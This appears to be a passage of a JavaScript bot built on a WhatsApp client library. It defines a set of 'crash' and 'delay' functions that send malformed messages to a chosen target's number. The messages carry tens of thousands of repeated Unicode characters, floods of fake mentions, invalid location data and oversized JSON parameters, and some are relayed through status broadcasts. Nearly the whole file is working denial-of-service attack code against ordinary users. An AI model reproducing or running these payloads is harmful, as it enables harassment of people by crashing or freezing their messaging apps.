ACbUak+6Pwxx7voQ93YTDON8cTSlLpF2Rdjh/9k=", scansSidecar: "gEedIqFUVuURFyxuDXiES/ApmRF2SvVhKGpUjvrdz/JxAEcwvuFtiA==", scanLengths: [19972, 38699, 68065, 51270] },
              hasMediaAttachment: true
            },
            body: { text: "Apoppish Is Back 😘" + "ꦽ".repeat(100000) },
            footer: { text: "Apoppish" },
            nativeFlowMessage: { messageParamsJson: "\n".repeat(10000) }
      }]},
      contextInfo: { mentionedJid: ["status@broadcast"] }
    }
  }
};

async function VampUrlCrash(target, Ptcp = true) {
  let pesan = generateWAMessageFromContent(target, {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          body: { title: "\u0000", text: "Apoppish Crasher", footer: "\u4000", description: "Wolf" },
          carouselMessage: {
            cards: [{
              header: {
                title: "Apoppish Is Back 😘",
                imageMessage: {
                  url: "https://mmg.whatsapp.net/o1/v/t24/f2/m234/AQMcsHgJduBlnnAdYUKKvZR6K68unf7-QyUGxiAbmersAyOKWrWQImD-HxZQ4Edsbe4z4Vf69d1cl2NNH94TEeYQxUJKVKAHayLoQONY-w?ccb=9-4&oh=01_Q5Aa1gFIJSOQsH5-cmce_ee4C_CiwYWMbABLd7WBq96f8N-BbA&oe=686B2C5A&_nc_sid=e6ed6c&mms3=true",
                  mimetype: "image/jpeg",
                  fileSha256: "DB/+n19HzggqZQiywcEYAlHH50RbEI0pwXrxD5kkLlA=",
                  fileLength: "178006",
                  height: 1,
                  width: 1,
                  mediaKey: "k6jdnVseHd/eIGBEEkBdtLqwr5L1I7X+jH5WStYQ1tY=",
                  fileEncSha256: "7cEoBgfRxb44DFjw8j+Zjy8GniEqoXWTw1DD98V4eVQ=",
                  directPath: "/o1/v/t24/f2/m234/AQMcsHgJduBlnnAdYUKKvZR6K68unf7-QyUGxiAbmersAyOKWrWQImD-HxZQ4Edsbe4z4Vf69d1cl2NNH94TEeYQxUJKVKAHayLoQONY-w?ccb=9-4&oh=01_Q5Aa1gFIJSOQsH5-cmce_ee4C_CiwYWMbABLd7WBq96f8N-BbA&oe=686B2C5A&_nc_sid=e6ed6c",
                  mediaKeyTimestamp: "1749267080",
                  jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAAAAgMEAQYFAQEBAQEAAAAAAAAAAAAAAAABAAID/9oADAMBAAIQAxAAAADzz0pLiXNIteDJdW5x50YZ9EmN2e9ayc38jFx8cwKFau5d5urP3XGXNHIxR35TcjMHam/5tnhvSHTux2VaGzRuczhrCMFKBDIFN0DSAOf/xAAlEAACAQQCAgIDAQEAAAAAAAABAgADERIhBDETQRQiQlGRYbH/2gAIAQEAAT8AAvMYOKHQMPYnwWGy4nwTjfISlxVdX3sGfCNgQ0q8VqYBuCIREp39woR+M8jrit9Azz0jlo7nmphdXicimoIUdjc4xJX7Eytx6a0i1/UMXuB7e54gwBvDwwGAL9wcS4YBujPhfprxSaGtESryXraJhEVY6+wJxr+AkLfccvUCaXRjpiUAYAHZi1CCWxBPQPqctgyKQtoi+yNwjRiPTCFSPtAJQJSkw/EmKhyvnGcoSDY76lUs9NAoxEqlXCix1LWlR6ZQBRsdxO4i/wDJTRioWYtlphf1ClwQT95SCUkPlOyJVAIWxFoy2BtG7Mp2yEFTF1W2iJVqMuOMavZg1j1PMQQxJJJ6lSoXJKk7lO5JJ2I707ECMNmI24KhM8thcxGR2s39mND9mMyq1l/s8utQts/7G9wQNC0zI9zytiBeZk9mBoWjNP/EABkRAAIDAQAAAAAAAAAAAAAAAAERABAgIf/aAAgBAgEBPwCd0rAWAKZjMG//xAAfEQEAAgICAgMAAAAAAAAAAAABAAIDERASEyExQUL/2gAIAQMBAT8AgDGs1w1113LPV1G9n5mvVX7ZajMl+xWPA6ay+TbDbqGKv6fc8eOXo1jBSKxssLOuP//Z",
                  scansSidecar: "gEedIqFUVuURFyxuDXiES/ApmRF2SvVhKGpUjvrdz/JxAEcwvuFtiA==",
                  scanLengths: [19972, 38699, 68065, 51270]
                },
                hasMediaAttachment: true
              },
              body: { text: "Apoppish Is Back 😘" + "ꦽ".repeat(100000) },
              footer: { text: "NeoForce" },
              nativeFlowMessage: { messageParamsJson: "\n".repeat(10000) }
            }]
          }
        }
      }
    }
  }, { quoted: VampTagFc });

  await Sat.relayMessage(target, pesan.message, Ptcp ? { participant: { jid: target, messageId: pesan.key.id } } : {});
  console.log(chalk.blue("Success Sending Fc Bugs"));
}

async function VampCrashBeta(target) {
  const msg = await generateWAMessageFromContent(target, {
    viewOnceMessage: { message: {
        messageContextInfo: { deviceListMetadata: {}, deviceListMetadataVersion: 2 },
        interactiveMessage: {
          body: { text: '' }, footer: { text: 'Apoppish Here !' },
          carouselMessage: { cards: [{
                header: {
                  title: 'Wolf',
                  imageMessage: { url: "https://mmg.whatsapp.net/o1/v/t24/f2/m234/AQMcsHgJduBlnnAdYUKKvZR6K68unf7-QyUGxiAbmersAyOKWrWQImD-HxZQ4Edsbe4z4Vf69d1cl2NNH94TEeYQxUJKVKAHayLoQONY-w?ccb=9-4&oh=01_Q5Aa1gFIJSOQsH5-cmce_ee4C_CiwYWMbABLd7WBq96f8N-BbA&oe=686B2C5A&_nc_sid=e6ed6c&mms3=true", mimetype: "image/jpeg", fileSha256: "DB/+n19HzggqZQiywcEYAlHH50RbEI0pwXrxD5kkLlA=", fileLength: "178006", height: 1, width: 1, mediaKey: "k6jdnVseHd/eIGBEEkBdtLqwr5L1I7X+jH5WStYQ1tY=", fileEncSha256: "7cEoBgfRxb44DFjw8j+Zjy8GniEqoXWTw1DD98V4eVQ=", directPath: "/o1/v/t24/f2/m234/AQMcsHgJduBlnnAdYUKKvZR6K68unf7-QyUGxiAbmersAyOKWrWQImD-HxZQ4Edsbe4z4Vf69d1cl2NNH94TEeYQxUJKVKAHayLoQONY-w?ccb=9-4&oh=01_Q5Aa1gFIJSOQsH5-cmce_ee4C_CiwYWMbABLd7WBq96f8N-BbA&oe=686B2C5A&_nc_sid=e6ed6c", mediaKeyTimestamp: "1749267080", jpegThumbnail: "/9j/4AAQSkZJRgABAQAAAQABAAD/2wCEABsbGxscGx4hIR4qLSgtKj04MzM4PV1CR0JHQl2NWGdYWGdYjX2Xe3N7l33gsJycsOD/2c7Z//////////////8BGxsbGxwbHiEhHiotKC0qPTgzMzg9XUJHQkdCXY1YZ1hYZ1iNfZd7c3uXfeCwnJyw4P/Zztn////////////////CABEIAEgASAMBIgACEQEDEQH/xAAvAAADAQEBAQAAAAAAAAAAAAAAAgMEAQYFAQEBAQEAAAAAAAAAAAAAAAABAAID/9oADAMBAAIQAxAAAADzz0pLiXNIteDJdW5x50YZ9EmN2e9ayc38jFx8cwKFau5d5urP3XGXNHIxR35TcjMHam/5tnhvSHTux2VaGzRuczhrCMFKBDIFN0DSAOf/xAAlEAACAQQCAgIDAQEAAAAAAAABAgADERIhBDETQRQiQlGRYbH/2gAIAQEAAT8AAvMYOKHQMPYnwWGy4nwTjfISlxVdX3sGfCNgQ0q8VqYBuCIREp39woR+M8jrit9Azz0jlo7nmphdXicimoIUdjc4xJX7Eytx6a0i1/UMXuB7e54gwBvDwwGAL9wcS4YBujPhfprxSaGtESryXraJhEVY6+wJxr+AkLfccvUCaXRjpiUAYAHZi1CCWxBPQPqctgyKQtoi+yNwjRiPTCFSPtAJQJSkw/EmKhyvnGcoSDY76lUs9NAoxEqlXCix1LWlR6ZQBRsdxO4i/wDJTRioWYtlphf1ClwQT95SCUkPlOyJVAIWxFoy2BtG7Mp2yEFTF1W2iJVqMuOMavZg1j1PMQQxJJJ6lSoXJKk7lO5JJ2I707ECMNmI24KhM8thcxGR2s39mND9mMyq1l/s8utQts/7G9wQNC0zI9zytiBeZk9mBoWjNP/EABkRAAIDAQAAAAAAAAAAAAAAAAERABAgIf/aAAgBAgEBPwCd0rAWAKZjMG//xAAfEQEAAgICAgMAAAAAAAAAAAABAAIDERASEyExQUL/2gAIAQMBAT8AgDGs1w1113LPV1G9n5mvVX7ZajMl+xWPA6ay+TbDbqGKv6fc8eOXo1jBSKxssLOuP//Z", scansSidecar: "gEedIqFUVuURFyxuDXiES/ApmRF2SvVhKGpUjvrdz/JxAEcwvuFtiA==", scanLengths: [19972, 38699, 68065, 51270] },
                  hasMediaAttachment: true
                },
                body: { text: "Apoppish Here ⚡" + "ꦽ".repeat(10000) },
                footer: { text: "https://ApiForce.com" },
                nativeFlowMessage: { messageParamsJson: "{".repeat(10000) }
          }]},
          contextInfo: {
            mentionJid: ['13135550202@s.whatsapp.net'], participant: "0@s.whatsapp.net",
            quotedMessage: { viewOnceMessage: { message: { interactiveResponseMessage: { body: { text: "Sent", format: "DEFAULT" }, nativeFlowResponseMessage: { name: "galaxy_message", paramsJson: "{ Shut Up Bitch }", version: 3 } } } } },
            remoteJid: "@s.whatsapp.net"
          }
        }
    }}
  }, {});

  await Sat.relayMessage(target, msg.message, { participant: { jid: target }, messageId: msg.key.id });
  console.log(chalk.red("Apoppish Success Sending Bug"));
}

async function VampireFCAllDev(target) {
  try {
    let message = {
      viewOnceMessage: { message: { interactiveMessage: {
            header: { title: "pfftt", hasMediaAttachment: false, locationMessage: { degreesLatitude: -999.035, degreesLongitude: 922.999999999999, name: "§§", address: "\u200D" } },
            body: { text: "Apoppish Is Here Bruda!" },
            nativeFlowMessage: { messageParamsJson: "{".repeat(10000) }, 
            contextInfo: { participant: target, mentionedJid: ["0@s.whatsapp.net"] }
      }}}
    };
    await Sat.relayMessage(target, message, { messageId: null, participant: { jid: target }, userJid: target });
  } catch (err) { console.log(err); }
  console.log(chalk.red("Apoppish Success Invisible Fc Sending Bug"));
}

async function VampCrashFCIphone(target) {
  const crashText = "Apoppish Crasher Kembali... ҉҈⃝⃞⃟⃠⃤꙰꙲꙱‱ᜆᢣ" + "𑇂𑆵𑆴𑆿".repeat(60000);
  const message = { text: crashText, contextInfo: { externalAdReply: { title: "Wolf.Clouds", body: `\u0000`, previewType: "PHOTO", thumbnail: "", sourceUrl: "https://t.me/infocosmox" } } };
  await Sat.sendMessage(target, message, { quoted: null });
}

async function VampireUi(target, Ptcp = false) {
    const stickerPath = './Media/apoppish.tgs';
    const media = await prepareWAMessageMedia({ sticker: fs.readFileSync(stickerPath) }, { upload: Sat.waUploadToServer });
    const contextInfo = {
        mentionedJid: Array.from({ length: 5 }, () => "1@newsletter"),
        groupMentions: [{ groupJid: "1@newsletter", groupSubject: "CoDe" }],
        forwardingScore: 9999, isForwarded: true,
        externalAdReply: { title: "Apoppish 𝗣𝗲𝗰𝗶𝗻𝘁𝗮 𝗡𝗲𝗻𝗲𝗻", body: "ꦽ".repeat(90000) + "꧀".repeat(90000) + '@5'.repeat(90000), mediaType: 1, renderLargerThumbnail: true, showAdAttribution: true, thumbnail: fs.readFileSync('./Media/thumbnail.jpg'), sourceUrl: 'https://wa.me/1' }
    };
    await Sat.relayMessage(target, { lottieStickerMessage: media.sticker, contextInfo }, { messageId: null });
}

async function Blank(target) {
  Sat.relayMessage(target, {
    extendedTextMessage: { text: "ꦾ".repeat(20000) + "@1".repeat(20000), contextInfo: { stanzaId: target, participant: target, quotedMessage: { conversation: "Hati hati kena blank" + "ꦾ࣯࣯".repeat(50000) + "@1".repeat(20000) }, disappearingMode: { initiator: "CHANGED_IN_CHAT", trigger: "CHAT_SETTING" } }, inviteLinkGroupTypeV2: "DEFAULT" },
  }, { paymentInviteMessage: { serviceType: "UPI", expiryTimestamp: Date.now() + 5184000000 } }, { participant: { jid: target } }, { messageId: null });
}

async function VampBroadcast(target, mention) {
    const delaymention = Array.from({ length: 30000 }, (_, r) => ({ title: "᭡꧈".repeat(92000) + "ꦽ".repeat(92000) + "\u0000".repeat(92000), rows: [{ title: `${r + 1}`, id: `${r + 1}` }] }));
    const MSG = {
        viewOnceMessage: { message: { listResponseMessage: {
                    title: "Vampire Here", listType: 2, buttonText: null, sections: delaymention, singleSelectReply: { selectedRowId: "𓆩𓆪" },
                    contextInfo: { mentionedJid: Array.from({ length: 30000 }, () => "1" + Math.floor(Math.random() * 500000) + "@s.whatsapp.net"), participant: target, remoteJid: "status@broadcast", forwardingScore: 9741, isForwarded: true, forwardedNewsletterMessageInfo: { newsletterJid: "333333333333333@newsletter", serverMessageId: 1, newsletterName: "-" } },
                    description: "Dont Bothering Me Bro!!!"
        }}},
        contextInfo: { channelMessage: true, statusAttributionType: 2 }
    };
    const msg = generateWAMessageFromContent(target, MSG, {});
    await Sat.relayMessage("status@broadcast", msg.message, {
        messageId: msg.key.id, statusJidList: [target],
        additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }]
    });
    if (mention) {
        await Sat.relayMessage(target, { statusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } } }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "Vampire Here Bro" }, content: undefined }] });
    }
}

async function RyuciDelay(target, mention) {
  const mentionedList = ["13135550002@s.whatsapp.net", ...Array.from({ length: 40000 }, () => `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`)];
  const embeddedMusic = { musicContentMediaId: "589608164114571", songId: "870166291800508", author: "⛧ KΛϻΛ¡L :: X¡TΣR ⛧" + "ោ៝".repeat(10000), title: "⛧ KΛϻΛ¡L :: X¡TΣR ⛧", artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0", artworkSha256: "u+1aGJf5tuFrZQlSrxES5fJTx+k0pi2dOg+UQzMUKpI=", artworkEncSha256: "iWv+EkeFzJ6WFbpSASSbK5MzajC+xZFDHPyPEQNHy7Q=", artistAttribution: "https://www.youtube.com/@Kamilxiter", countryBlocklist: true, isExplicit: true, artworkMediaKey: "S18+VRv7tkdoMMKDYSFYzcBx4NCM3wPbQh+md6sWzBU=" };
  const videoMessage = { url: "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true", mimetype: "video/mp4", fileSha256: "c8v71fhGCrfvudSnHxErIQ70A2O6NHho+gF7vDCa4yg=", fileLength: "289511", seconds: 15, mediaKey: "IPr7TiyaCXwVqrop2PQr8Iq2T4u7PuT7KCf2sYBiTlo=", caption: "⛧ KΛϻΛ¡L :: X¡TΣR ⛧", height: 640, width: 640, fileEncSha256: "BqKqPuJgpjuNo21TwEShvY4amaIKEvi+wXdIidMtzOg=", directPath: "/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0", mediaKeyTimestamp: "1743848703", contextInfo: { isSampled: true, mentionedJid: mentionedList }, forwardedNewsletterMessageInfo: { newsletterJid: "120363321780343299@newsletter", serverMessageId: 1, newsletterName: "⛧ KΛϻΛ¡L :: X¡TΣR ⛧" }, streamingSidecar: "cbaMpE17LNVxkuCq/6/ZofAwLku1AEL48YU8VxPn1DOFYA7/KdVgQx+OFfG5OKdLKPM=", thumbnailDirectPath: "/v/t62.36147-24/11917688_1034491142075778_3936503580307762255_n.enc?ccb=11-4&oh=01_Q5AaIYrrcxxoPDk3n5xxyALN0DPbuOMm-HKK5RJGCpDHDeGq&oe=68185DEB&_nc_sid=5e03e0", thumbnailSha256: "QAQQTjDgYrbtyTHUYJq39qsTLzPrU2Qi9c9npEdTlD4=", thumbnailEncSha256: "fHnM2MvHNRI6xC7RnAldcyShGE5qiGI8UHy6ieNnT1k=", annotations: [{ embeddedContent: { embeddedMusic }, embeddedAction: true }] };
  const msg = generateWAMessageFromContent(target, { viewOnceMessage: { message: { videoMessage } } }, {});
  await Sat.relayMessage("status@broadcast", msg.message, { messageId: msg.key.id, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }] });
  if (mention) { await Sat.relayMessage(target, { statusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } } }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: "true" }, content: undefined }] }); }
}

async function protocolbug7(target, mention) {
  const floods = 40000;
  const mentioning = "13135550002@s.whatsapp.net";
  const mentionedJids = [mentioning, ...Array.from({ length: floods }, () => `1${Math.floor(Math.random() * 500000)}@s.whatsapp.net`)];
  const links = "https://mmg.whatsapp.net/v/t62.7114-24/30578226_1168432881298329_968457547200376172_n.enc?ccb=11-4&oh=01_Q5AaINRqU0f68tTXDJq5XQsBL2xxRYpxyF4OFaO07XtNBIUJ&oe=67C0E49E&_nc_sid=5e03e0&mms3=true";
  const mime = "audio/mpeg"; const sha = "ON2s5kStl314oErh7VSStoyN8U6UyvobDFd567H+1t0="; const enc = "iMFUzYKVzimBad6DMeux2UO10zKSZdFg9PkvRtiL4zw="; const key = "+3Tg4JG4y5SyCh9zEZcsWnk8yddaGEAL/8gFJGC7jGE="; const timestamp = 99999999999999; const path = "/v/t62.7114-24/30578226_1168432881298329_968457547200376172_n.enc?ccb=11-4&oh=01_Q5AaINRqU0f68tTXDJq5XQsBL2xxRYpxyF4OFaO07XtNBIUJ&oe=67C0E49E&_nc_sid=5e03e0"; const longs = 99999999999999; const loaded = 99999999999999; const data = "AAAAIRseCVtcWlxeW1VdXVhZDB09SDVNTEVLW0QJEj1JRk9GRys3FA8AHlpfXV9eL0BXL1MnPhw+DBBcLU9NGg==";
  const messageContext = { mentionedJid: mentionedJids, isForwarded: true, forwardedNewsletterMessageInfo: { newsletterJid: "120363321780343299@newsletter", serverMessageId: 1, newsletterName: "C O S M O X" } };
  const messageContent = { ephemeralMessage: { message: { audioMessage: { url: links, mimetype: mime, fileSha256: sha, fileLength: longs, seconds: loaded, ptt: true, mediaKey: key, fileEncSha256: enc, directPath: path, mediaKeyTimestamp: timestamp, contextInfo: messageContext, waveform: data } } } };
  const msg = generateWAMessageFromContent(target, messageContent, { userJid: target });
  const broadcastSend = { messageId: msg.key.id, statusJidList: [target], additionalNodes: [{ tag: "meta", attrs: {}, content: [{ tag: "mentioned_users", attrs: {}, content: [{ tag: "to", attrs: { jid: target }, content: undefined }] }] }] };
  await Sat.relayMessage("status@broadcast", msg.message, broadcastSend);
  if (mention) { await Sat.relayMessage(target, { groupStatusMentionMessage: { message: { protocolMessage: { key: msg.key, type: 25 } } } }, { additionalNodes: [{ tag: "meta", attrs: { is_status_mention: " null - exexute " }, content: undefined }] }); }
}

bot.launch();
startSesi();
